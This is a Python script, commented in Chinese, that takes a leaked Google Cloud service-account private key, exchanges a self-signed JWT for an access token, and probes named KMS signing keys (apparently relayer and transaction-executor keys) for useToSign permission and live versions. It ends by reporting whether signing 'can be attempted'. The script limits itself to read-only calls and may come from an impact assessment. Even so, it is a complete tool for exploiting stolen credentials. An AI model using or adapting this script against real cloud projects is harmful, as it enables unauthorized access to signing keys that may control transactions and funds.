#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GCP SA -> KMS 权限边界探测（只读）

目的：回答三个问题
  1) 这份泄露的 SA 私钥能换出什么 token（scope 多大）？
  2) 它对目标 cryptoKey 到底有没有 useToSign？
  3) 有权限的话，能不能真的签出东西（版本是否可用）？

只做只读调用：
  - POST https://oauth2.googleapis.com/token          (jwt-bearer)
  - POST .../cryptoKeys/<KEY>:testIamPermissions
  - GET  .../cryptoKeys/<KEY>/cryptoKeyVersions/<n>/publicKey
绝不调用 asymmetricSign / createVersion / setIamPolicy。

用法：
  python3 gcp_kms_usetosign_boundary.py \
    --sa storage-service-account.json \
    --project <PROJECT_ID> --location <REGION> --keyring <KEYRING> \
    --keys multistep-txn-executor,cctp-relayer-evm \
    --versions 1,2,3,4,5,6,7,8,9
"""
import argparse
import base64
import json
import time
import urllib.request
import urllib.error

TOKEN_URL = "https://oauth2.googleapis.com/token"
KMS = "https://cloudkms.googleapis.com/v1"
SCOPE = "https://www.googleapis.com/auth/cloud-platform"


def b64url(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).decode().rstrip("=")


def make_assertion(sa: dict, scope: str = SCOPE, aud: str = TOKEN_URL,
                   lifetime: int = 3600) -> str:
    """用 SA 私钥自签 RS256 JWT（jwt-bearer grant 的 assertion 参数）。"""
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding

    now = int(time.time())
    header = {"alg": "RS256", "typ": "JWT"}
    if sa.get("private_key_id"):
        header["kid"] = sa["private_key_id"]
    claim = {
        "iss": sa["client_email"],
        "scope": scope,
        "aud": aud,
        "iat": now,
        "exp": now + lifetime,
    }
    signing_input = (b64url(json.dumps(header, separators=(",", ":")).encode())
                     + "." +
                     b64url(json.dumps(claim, separators=(",", ":")).encode()))
    key = serialization.load_pem_private_key(sa["private_key"].encode(), password=None)
    sig = key.sign(signing_input.encode(), padding.PKCS1v15(), hashes.SHA256())
    return signing_input + "." + b64url(sig)


def exchange(assertion: str) -> dict:
    body = ("grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer"
            f"&assertion={assertion}").encode()
    req = urllib.request.Request(
        TOKEN_URL, data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"})
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read())


def api(url: str, token: str, body: dict | None = None, method: str = "GET"):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            payload = json.loads(raw or b"{}")
        except Exception:
            payload = {"raw": raw.decode(errors="replace")}
        return e.code, payload


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--sa", required=True)
    ap.add_argument("--project", required=True)
    ap.add_argument("--location", required=True)
    ap.add_argument("--keyring", required=True)
    ap.add_argument("--keys", required=True, help="逗号分隔的 cryptoKey 名")
    ap.add_argument("--versions", default="1,2,3,4,5,6,7,8,9")
    args = ap.parse_args()

    sa = json.load(open(args.sa))
    print(f"[sa] client_email={sa['client_email']} project_id={sa.get('project_id')}")

    tok = exchange(make_assertion(sa))
    token = tok["access_token"]
    print(f"[token] ok expires_in={tok.get('expires_in')} "
          f"scope={tok.get('scope', '')[:80]}...")

    base = (f"{KMS}/projects/{args.project}/locations/{args.location}"
            f"/keyRings/{args.keyring}/cryptoKeys")

    wanted = ["cloudkms.cryptoKeyVersions.useToSign",
              "cloudkms.cryptoKeyVersions.useToVerify"]

    for key in [k.strip() for k in args.keys.split(",") if k.strip()]:
        st, body = api(f"{base}/{key}:testIamPermissions", token,
                       {"permissions": wanted}, method="POST")
        granted = body.get("permissions", [])
        print(f"\n[key {key}] testIamPermissions -> {st}")
        print(f"  granted = {granted}")
        if "cloudkms.cryptoKeyVersions.useToSign" not in granted:
            print("  结论：无 useToSign，签名路线不成立")
            continue

        alive = []
        for v in [x.strip() for x in args.versions.split(",") if x.strip()]:
            st2, body2 = api(f"{base}/{key}/cryptoKeyVersions/{v}/publicKey", token)
            state = body2.get("error", {}).get("status") or "OK"
            reason = body2.get("error", {}).get("message", "")[:70]
            print(f"  v{v:<2} -> {st2} {state} {reason}")
            if st2 == 200:
                alive.append(v)

        if alive:
            print(f"  结论：有权限且版本可用 -> 可尝试 asymmetricSign（版本 {alive}）")
        else:
            print("  结论：有权限但所有版本 DESTROYED/不存在 -> 签名不可落地")


if __name__ == "__main__":
    main()